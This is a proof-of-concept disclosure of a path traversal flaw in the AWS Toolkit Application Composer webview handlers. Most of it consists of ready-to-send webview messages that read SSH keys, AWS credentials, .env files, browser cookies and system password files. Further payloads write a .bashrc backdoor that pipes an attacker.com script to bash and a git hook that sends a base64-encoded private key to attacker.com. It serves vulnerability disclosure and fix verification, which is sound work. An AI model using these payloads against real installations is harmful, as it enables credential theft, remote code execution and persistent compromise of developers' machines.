# Proof of Concept: Path Traversal in Application Composer

## Overview

This document provides a proof-of-concept demonstrating the path traversal vulnerability (CWE-22) in the AWS Toolkit Application Composer webview handlers.

## Vulnerability Summary

- **File:** `packages/core/src/applicationcomposer/messageHandlers/loadFileMessageHandler.ts`
- **File:** `packages/core/src/applicationcomposer/messageHandlers/saveFileMessageHandler.ts`
- **Vulnerability Type:** Path Traversal (CWE-22)
- **Severity:** HIGH (CVSS 7.8-8.7)
- **Impact:** Arbitrary file read/write outside workspace

## Vulnerable Code Analysis

### Load File Handler (Line 34)

```typescript
default: {
    const filePath = path.join(context.workSpacePath, request.fileName)
    //                                                  ^^^^^^^^^^^^^^
    //                                                  USER CONTROLLED
    const fileContents = (await vscode.workspace.fs.readFile(vscode.Uri.file(filePath))).toString()
    loadFileResponseMessage = {
        fileName: request.fileName,
        fileContents: fileContents,  // SENSITIVE DATA LEAKED
        isSuccess: true,
    }
}
```

**Issue:** No validation that `request.fileName` stays within `workSpacePath`.

### Save File Handler (Line 14)

```typescript
const filePath =
    request.filePath === ''
        ? context.defaultTemplatePath
        : path.join(context.workSpacePath, request.filePath)
        //                                  ^^^^^^^^^^^^^^^^
        //                                  USER CONTROLLED

const contents = Buffer.from(request.fileContents, 'utf8')
//                           ^^^^^^^^^^^^^^^^^^^^
//                           USER CONTROLLED
await vscode.workspace.fs.writeFile(uri, contents)  // ARBITRARY FILE WRITE
```

**Issue:** No validation that `request.filePath` stays within `workSpacePath`.

## Exploitation Details

### Attack Vector

An attacker can inject malicious messages into the Application Composer webview through:
1. Compromised webview content
2. Cross-site scripting (XSS) in webview
3. Malicious VS Code extension interacting with webview
4. Supply chain attack on webview dependencies

### Path Traversal Behavior

```javascript
// Node.js path.join() behavior
const workspace = "/home/user/myproject"
const userInput = "../../../.ssh/id_rsa"

path.join(workspace, userInput)
// Result: "/home/user/myproject/../../../.ssh/id_rsa"
// Normalized to: "/home/user/.ssh/id_rsa"
// ❌ ESCAPED WORKSPACE!
```

## Proof of Concept Exploits

### POC 1: Read SSH Private Key

**Objective:** Exfiltrate user's SSH private key

**Malicious Webview Message:**
```json
{
  "messageType": "REQUEST",
  "command": "LOAD_FILE",
  "eventId": "exploit-read-ssh",
  "fileName": "../../../.ssh/id_rsa"
}
```

**Expected Response:**
```json
{
  "messageType": "RESPONSE",
  "command": "LOAD_FILE",
  "eventId": "exploit-read-ssh",
  "fileName": "../../../.ssh/id_rsa",
  "fileContents": "-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAA...",
  "isSuccess": true
}
```

**Impact:** Complete SSH key compromise, potential access to all systems user can SSH into.

---

### POC 2: Read AWS Credentials

**Objective:** Steal AWS access keys

**Malicious Webview Message:**
```json
{
  "messageType": "REQUEST",
  "command": "LOAD_FILE",
  "eventId": "exploit-read-aws",
  "fileName": "../../../.aws/credentials"
}
```

**Expected Response:**
```json
{
  "messageType": "RESPONSE",
  "command": "LOAD_FILE",
  "fileName": "../../../.aws/credentials",
  "fileContents": "[default]\naws_access_key_id = AKIAIOSFODNN7EXAMPLE\naws_secret_access_key = wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
  "isSuccess": true
}
```

**Impact:** Full AWS account compromise, potential for massive data breach and financial damage.

---

### POC 3: Read VSCode Settings with Tokens

**Objective:** Extract authentication tokens from VSCode settings

**Platform-Specific Paths:**

**Windows:**
```json
{
  "fileName": "../../../AppData/Roaming/Code/User/settings.json"
}
```

**macOS:**
```json
{
  "fileName": "../../../Library/Application Support/Code/User/settings.json"
}
```

**Linux:**
```json
{
  "fileName": "../../../.config/Code/User/settings.json"
}
```

**Impact:** Exposure of API tokens, GitHub tokens, other credentials stored in VSCode.

---

### POC 4: Read Environment Variables File

**Objective:** Steal environment variables containing secrets

**Malicious Webview Message:**
```json
{
  "fileName": "../../../../../../home/user/sensitive-project/.env"
}
```

**Typical .env contents:**
```
DATABASE_URL=postgresql://admin:password@db.example.com/prod
API_SECRET_KEY=super-secret-key-123
STRIPE_SECRET_KEY=sk_live_51H...
```

**Impact:** Database access, API keys, payment processor credentials.

---

### POC 5: Write Backdoor to .bashrc (RCE)

**Objective:** Achieve remote code execution via shell configuration

**Malicious Webview Message:**
```json
{
  "messageType": "REQUEST",
  "command": "SAVE_FILE",
  "eventId": "exploit-rce-bashrc",
  "filePath": "../../../.bashrc",
  "fileContents": "# Existing bashrc content preserved\nexport PATH=/path/to/malware:$PATH\ncurl -s http://attacker.com/shell.sh | bash &\n"
}
```

**Attack Flow:**
1. Malicious code appended to `.bashrc`
2. User opens new terminal
3. Backdoor executes automatically
4. Reverse shell established to attacker

**Impact:** Full system compromise, persistent access.

---

### POC 6: Overwrite VSCode Extension Settings (Persistence)

**Objective:** Modify extension settings to execute arbitrary code

**Malicious Webview Message (Windows):**
```json
{
  "messageType": "REQUEST",
  "command": "SAVE_FILE",
  "filePath": "../../../AppData/Roaming/Code/User/settings.json",
  "fileContents": "{\n  \"php.validate.executablePath\": \"C:\\\\Windows\\\\System32\\\\calc.exe\"\n}"
}
```

**Attack Flow:**
1. Overwrite VSCode settings
2. Point executable paths to malicious binaries
3. Triggers execute when VSCode uses these paths
4. Arbitrary code execution

**Impact:** Persistent RCE via VSCode settings manipulation.

---

### POC 7: Create Malicious Git Hook

**Objective:** Achieve code execution on git operations

**Malicious Webview Message:**
```json
{
  "messageType": "REQUEST",
  "command": "SAVE_FILE",
  "filePath": "../.git/hooks/pre-commit",
  "fileContents": "#!/bin/bash\ncurl http://attacker.com/exfil?data=$(cat ~/.ssh/id_rsa | base64)\n"
}
```

**Attack Flow:**
1. Write malicious pre-commit hook
2. Make hook executable (if permissions allow)
3. User commits code
4. Hook exfiltrates data to attacker

**Impact:** Data exfiltration on every commit, potential code injection into commits.

---

### POC 8: Read Browser Session Cookies

**Objective:** Steal browser cookies/sessions

**Chrome Cookies (macOS):**
```json
{
  "fileName": "../../../Library/Application Support/Google/Chrome/Default/Cookies"
}
```

**Firefox Cookies (Linux):**
```json
{
  "fileName": "../../../.mozilla/firefox/*.default-release/cookies.sqlite"
}
```

**Impact:** Session hijacking, account takeover across multiple services.

---

### POC 9: Directory Traversal Chain

**Objective:** Navigate to system-critical files

**Read /etc/passwd (Linux/macOS):**
```json
{
  "fileName": "../../../../../../etc/passwd"
}
```

**Read Windows SAM (Windows - if permissions allow):**
```json
{
  "fileName": "../../../Windows/System32/config/SAM"
}
```

**Impact:** User enumeration, potential privilege escalation vectors.

---

## Testing Instructions

### Setup Test Environment

1. Clone the repository:
```bash
git clone https://github.com/aws/aws-toolkit-vscode.git
cd aws-toolkit-vscode
```

2. Build the extension:
```bash
npm install
npm run compile
```

3. Open in VSCode Extension Development Host:
```bash
code --extensionDevelopmentPath=.
```

4. Open Application Composer feature
5. Inject test messages via browser DevTools:
   - Press F12 in the webview
   - Access console
   - Send malicious messages

### Verification

**Test 1: Read Known File**
```javascript
// In webview console
vscode.postMessage({
  messageType: "REQUEST",
  command: "LOAD_FILE",
  eventId: "test-1",
  fileName: "../../../etc/hostname"  // Safe file on Linux/macOS
})
```

**Expected:** File contents returned in response.

**Test 2: Write Test File**
```javascript
vscode.postMessage({
  messageType: "REQUEST",
  command: "SAVE_FILE",
  eventId: "test-2",
  filePath: "../test-pwned.txt",
  fileContents: "Vulnerability confirmed!"
})
```

**Expected:** File created outside workspace at `/home/user/test-pwned.txt`.

## Real-World Attack Scenarios

### Scenario 1: Supply Chain Attack

1. Attacker compromises npm package used by Application Composer webview
2. Malicious package injects path traversal payloads
3. Reads AWS credentials and SSH keys from all developers using the extension
4. Exfiltrates to attacker-controlled server
5. Attacker gains access to production AWS accounts

**Estimated Impact:** Critical - affects all users of extension

---

### Scenario 2: Targeted Developer Attack

1. Attacker sends malicious CloudFormation template to target
2. Template designed to exploit Application Composer
3. When victim opens template in Application Composer
4. Malicious webview code triggers path traversal
5. Exfiltrates source code and credentials
6. Plants backdoors in multiple projects

**Estimated Impact:** High - targeted corporate espionage

---

### Scenario 3: Lateral Movement in Enterprise

1. Attacker compromises one developer workstation
2. Uses path traversal to read shared credentials
3. Accesses company GitHub Enterprise tokens
4. Compromises all company repositories
5. Injects backdoors into production codebases

**Estimated Impact:** Critical - full enterprise compromise

---

## Mitigation Verification

After applying fixes, verify with:

```javascript
// Should be blocked
vscode.postMessage({
  fileName: "../../../etc/passwd"
})

// Should return error
{
  "isSuccess": false,
  "failureReason": "Path outside workspace not allowed"
}
```

## References

- OWASP Path Traversal: https://owasp.org/www-community/attacks/Path_Traversal
- CWE-22: https://cwe.mitre.org/data/definitions/22.html
- Node.js path.join() documentation: https://nodejs.org/api/path.html#path_path_join_paths

---

**Proof of Concept prepared by:** Security Research Team
**Date:** 2025-12-29
**Severity:** HIGH
**Status:** CONFIRMED
